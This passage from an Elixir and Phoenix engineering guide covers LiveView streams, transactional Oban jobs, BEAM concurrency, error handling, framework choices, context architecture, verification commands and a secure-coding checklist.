`insert_all/3` runs no changeset and fills no timestamps: validate the rows first and set `inserted_at` / `updated_at` yourself.

### P15 — LiveView memory and slow loads

`mount/3` runs twice (HTTP render, then the socket). Assigns stay in server memory for as long as the client is connected.

```elixir
# BAD: all rows kept in every connected socket; the slow query blocks both mounts
{:ok, assign(socket, orders: Orders.list_all(), stats: Orders.stats(scope))}

# GOOD: a stream keeps rows only in the browser; slow data loads in a task once the socket is connected
{:ok,
 socket
 |> stream(:orders, Orders.list_recent(scope, 50))
 |> assign_async(:stats, fn -> {:ok, %{stats: Orders.stats(scope)}} end)}
```

Template: `<tbody id="orders" phx-update="stream">` with `<tr :for={{dom_id, order} <- @streams.orders} id={dom_id}>`. Pass plain values such as `scope` into the function, never `socket` (it would be copied into the task).

### P13 / S14 — Oban: job and data in one transaction

```elixir
# BAD: email sent inside the request: slow, and lost when the node stops between the two lines
{:ok, order} = Repo.insert(changeset)
Mailer.deliver(receipt_email(order))

# GOOD: row and job commit together; a repeated run finds receipt_sent_at and does nothing
Ecto.Multi.new()
|> Ecto.Multi.insert(:order, changeset)
|> Oban.insert(:receipt_job, fn %{order: order} -> MyApp.ReceiptWorker.new(%{order_id: order.id}) end)
|> Repo.transact()

# GOOD (inside defmodule MyApp.ReceiptWorker)
use Oban.Worker, queue: :mailers, max_attempts: 5, unique: [period: 300, keys: [:order_id]]

def perform(%Oban.Job{args: %{"order_id" => order_id}}) do
  order = Orders.get_order!(order_id)
  if order.receipt_sent_at, do: :ok, else: Orders.send_receipt(order)
end
```

- Jobs run at least once: a crash after sending and before saving `receipt_sent_at` repeats the send, so pass payment and mail providers an idempotency key. A client retry of the order itself needs a unique idempotency-key column (S14).
- Prune jobs: Oban ≥ 2.24 `pruner: [max_age: {7, :days}]` at the top level of the config; older versions `plugins: [{Oban.Plugins.Pruner, max_age: 604_800}]` (still accepted).

## Concurrency model

- **The BEAM:** code runs in lightweight isolated processes, each with its own heap and garbage collector, preemptively scheduled by reduction count on one scheduler thread per core. Nothing mutable is shared; a message is copied into the receiver's heap, except binaries over 64 bytes, which are reference-counted and shared.
- **Consequences:** no data races and no locks in your code, and one slow process cannot stall the others. But a process handles one message at a time (P10), mailboxes are unbounded, and a large message costs one copy per receiver.
- **Safe to share:** ETS tables, `:persistent_term`, `:counters`, `:atomics`, `Registry`. Check-then-act over two ETS or GenServer calls is still a race: use one `GenServer.call/3`, `:ets.insert_new/2`, `:ets.update_counter/4`, or the database (S14).
- **Backpressure:** prefer `call` (the caller waits) to `cast` when producers can outrun the consumer; use GenStage / Broadway demand or a bounded `Task.async_stream/3`; alert on `message_queue_len`.
- **Timeouts and cancellation:** a `GenServer.call/3` timeout exits the caller while the server still finishes the work. `Task.shutdown/2` or `on_timeout: :kill_task` stops a task. Linked processes die together: tasks started from a LiveView or channel die when the client disconnects, so work that must finish goes to Oban.
- **Supervision:** a supervisor that sees more than `max_restarts` (3) crashes in `max_seconds` (5) exits itself and the failure climbs the tree. Put flaky connection workers under their own supervisor, and connect in `handle_continue/2` (return `{:ok, state, {:continue, :connect}}` from `init/1`), not in `init/1`.
- **Classic failures:** a GenServer calling itself (exits at once), or A calling B while B calls A (exit after 5 s); awaiting a Task that needs a database connection while holding the last one; `async: true` tests that share named ETS tables, `Application.put_env/3` or Mox global mode.

## Errors and resources

- **Expected failures** are values: `{:ok, value}` / `{:error, reason}` composed with `with`. **Unexpected** ones crash the process; the supervisor restarts it with clean state. Do not `rescue` to keep running on state you no longer trust.
- **Bang functions** (`Repo.get!/2`, `File.read!/1`, `Req.get!/2`) raise. Use them when failure is a bug or should become an error page: Phoenix turns `Ecto.NoResultsError` into 404 and `Ecto.Query.CastError` into 400.
- **Never swallow:** `rescue _ -> nil`, `catch :exit, _`, an ignored `{:error, changeset}` from `Repo.insert/2` or `Repo.update/2`, an ignored `{:error, step, value, changes}` from a Multi, `{:exit, reason}` items from `Task.async_stream/3`.
- **Transactions:** in `Repo.transact/2` returning `{:error, reason}` or raising rolls back the database only. HTTP calls, emails and files written inside are not undone: do them after commit or in an Oban job, and delete a stored file when the insert that references it fails.
- **Resources belong to processes:** `File.open(path, modes, fun)` closes the file when `fun` returns; use `try ... after` for other cleanup; ports, sockets and ETS tables are released when their owner exits; `Plug.Upload` temp files go when the request process ends.
- **At the boundary:** controllers use `action_fallback`; `handle_event/3` answers expected errors with `put_flash/3` or a changeset in the form; API errors come from `Ecto.Changeset.traverse_errors/2` (422), never from `inspect/1`. Log with `Logger.error/2` and metadata, without params or secrets (S16).

## Frameworks and architecture fit

| Style | Framework | Pick when |
|---|---|---|
| Full-stack MVC | Phoenix 1.8: controllers, HEEx components, contexts, Ecto | The default for web apps and JSON APIs |
| Server-rendered interactivity | Phoenix LiveView 1.2 | Interactive UI without a separate SPA; budget one stateful process per connected client |
| Realtime | Phoenix Channels, PubSub, Presence | Pushing to browsers and mobile apps; authorize in `connect/3`, `join/3` and `handle_in/3` |
| Declarative resources | Ash 3 (`ash_postgres`, `ash_phoenix`) | Many CRUD resources with generated APIs and `policies do` authorization; new projects that commit to it |
| Minimal | Plug with Bandit | Small services and webhooks without the Phoenix generators |
| GraphQL | Absinthe 1.14 with Dataloader | Clients need GraphQL; set `max_complexity` and authorize in resolvers |
| Data pipelines | Broadway 1.3, GenStage 1.3, Flow 1.2 (stable, last release 2023) | Queue or stream consumers with batching and backpressure |
| Numerical and ML | Nx 1.1, Bumblebee 0.8 | Tensors and model inference inside the BEAM |
| Embedded | Nerves 1.15 | Firmware for devices |

**Companions:** Ecto 3.15 with Postgrex, MyXQL or `ecto_sqlite3` · validation: `Ecto.Changeset` · auth: `mix phx.gen.auth` with `bcrypt_elixir` 4, `argon2_elixir` 5 or `pbkdf2_elixir` 3; Bodyguard 2.4 for policies · jobs: Oban 2.24 · HTTP: Req 0.7 (on Finch 0.25 and Mint), Tesla 1.23 · cache: Cachex 4.1, Nebulex 3.1 · rate limit: Hammer 7 · CORS: `cors_plug` 3.0 · tests: ExUnit, Mox, StreamData, `Ecto.Adapters.SQL.Sandbox`, PhoenixTest (controllers and LiveViews, no browser), Wallaby (real browser).

**Phoenix — switch on / watch out:** keep `protect_from_forgery` and `put_secure_browser_headers` and add a real CSP (`default-src 'self'; img-src 'self' data:; base-uri 'self'; frame-ancestors 'self'`) · set `encryption_salt`, `secure: true` (not in dev) and `max_age` on the session: the generator sets only `signing_salt` and `same_site` · `force_ssl` and `check_origin` in prod · every secret in `runtime.exs` · set `Plug.Parsers` limits deliberately · `filter_parameters` lists every secret field name · LiveDashboard and the Swoosh mailbox stay inside `if Application.compile_env(:my_app, :dev_routes)` or behind admin authentication.

**Ecto — switch on / watch out:** changesets with an explicit `cast/4` list are the only way in · every context query takes the scope · constraints in the database, mirrored by `*_constraint/3` · `Repo.transact/2` on Ecto ≥ 3.13, `Repo.transaction/2` before · `async: true` tests with `Ecto.Adapters.SQL.Sandbox.start_owner!(Repo, shared: not tags[:async])`.

Modular monolith (the Phoenix default): each context is a module with a public API.

```text
lib/my_app/
  accounts.ex, accounts/      # public API of the context; user.ex, scope.ex: schemas and changesets (validation)
  billing.ex                  # Billing.create_invoice(scope, attrs): authorization + Ecto.Multi live here
  billing/                    # invoice.ex, policy.ex, workers/charge_worker.ex
lib/my_app_web/               # router.ex, user_auth.ex, controllers/, live/, components/
```

- The web layer calls only context functions and never `Repo`. A context owns its schemas and tables; other contexts reach that data through its public functions, not through joins on its tables.
- **Validation** lives in changesets next to the schema. **Authorization** lives in the context function, driven by the `scope` argument (a query filter or `Billing.Policy.can?(scope, :refund, invoice)`). **Transactions** (`Ecto.Multi`, `Repo.transact/2`) live inside the context, never in controllers or LiveViews.
- Enforce it with Boundary 0.12: `use Boundary, deps: [MyApp.Accounts], exports: [Invoice]` in each context and `compilers: [:boundary] ++ Mix.compilers()` in `mix.exs`; forbidden calls become compile warnings.
- **Umbrella:** only when the apps are released or deployed separately or need different dependency sets. It still has one `mix.lock` and does not stop apps from calling each other; a single app with contexts and Boundary is simpler.

Clean / Hexagonal inside one context: behaviours are the ports.

```text
lib/my_app/billing/
  core/                       # pricing.ex, invoice_rules.ex: pure functions, no Repo, no HTTP
  ports/payment_gateway.ex    # @callback charge(invoice, token) :: {:ok, receipt} | {:error, reason}
  adapters/stripe_gateway.ex  # @behaviour MyApp.Billing.Ports.PaymentGateway, implemented with Req
```

Select the adapter with `Application.compile_env(:my_app, :payment_gateway)` (a module name, not a secret) and replace it in tests with `Mox.defmock(MyApp.PaymentGatewayMock, for: MyApp.Billing.Ports.PaymentGateway)`.

## Verify

```bash
mix format --check-formatted            # exit 0, no files listed
mix compile --warnings-as-errors        # includes the type checker's warnings
mix credo --strict                      # "found no issues"
mix dialyzer                            # dialyxir; the first run builds the PLT and takes minutes
mix test --warnings-as-errors --cover   # "0 failures"; coverage table at the end
mix sobelow --config --exit low         # without --exit it returns 0 even when it reports findings
mix deps.audit                          # "No vulnerabilities found."
mix hex.audit                           # "No retired or security advisory packages found"
mix deps.unlock --check-unused          # exit 0: mix.lock has no leftover entries
MIX_ENV=prod mix run bench/hot_path.exs # Benchee: compare ips, deviation and memory between scenarios
```

Hostile-input tests are part of the feature (gate item 10):

- another user's record: `assert_raise Ecto.NoResultsError, fn -> Blog.get_post!(scope, foreign_post.id) end`, with `foreign_post` created under a second `user_scope_fixture()`;
- a forged LiveView event: `render_hook(view, "delete", %{"id" => foreign_post.id})` must fail and the row must still exist;
- an oversized body (413), an unknown sort key, a duplicate submit (unique constraint);
- a dependency timeout: a `Req.Test.stub/2` that calls `Req.Test.transport_error(conn, :timeout)`, or Mox.

## Checklist

1. No `String.to_atom/1`, `keys: :atoms`, `binary_to_term`, `Code.eval_*` or `EEx.eval_*` on external data; dynamic names come from maps or function clauses.
2. Every query uses `^` bindings; no interpolated string reaches `Repo.query` or `Ecto.Adapters.SQL.query`; sort and filter columns come from an allowlist; `LIKE` wildcards are escaped.
3. External input passes a changeset with an explicit `cast/4` list; role, owner and tenant fields are never cast; database constraints back the uniqueness checks.
4. Every context function takes the scope and filters by user or tenant; every non-public `live` route sits in an authenticated `live_session`; every LiveView `mount/3`, `handle_params/3`, `handle_event/3` and channel callback re-checks access.
5. Secrets are read in `config/runtime.exs`; `filter_parameters` and `redact: true` cover every secret field; nothing secret is in assigns, logs or JSON output.
6. Session is renewed on login and logout; cookies carry `secure`, `http_only`, `same_site` and `max_age`; `Phoenix.Token.verify/4` has an explicit `max_age`; secrets are compared with `Plug.Crypto.secure_compare/2`.
7. Body, upload, page-size and query-complexity limits are set; login and other expensive endpoints are rate-limited; the client IP comes from a trusted-proxy-aware plug.
8. Uploads and downloads: server-generated names, `Path.safe_relative/2`, type from content, storage outside `priv/static`.
9. Outbound calls have `receive_timeout`, `request_timeout` and a connect timeout; user-supplied URLs pass the resolve-and-classify check with redirects off.
10. No query inside a loop; lists have `limit:`; large data is streamed (`File.stream!`, `Repo.stream`, LiveView streams); fan-out uses `max_concurrency:`.
11. No GenServer does I/O for its callers; multi-step writes use `Ecto.Multi` / `Repo.transact/2`; side effects run in idempotent Oban jobs inserted in the same transaction.
12. Releases: distribution is off or firewalled, the dashboard is behind admin authentication, `mix deps.audit`, `mix hex.audit` and `mix sobelow --exit low` are clean, and every command under *Verify* was run and read.
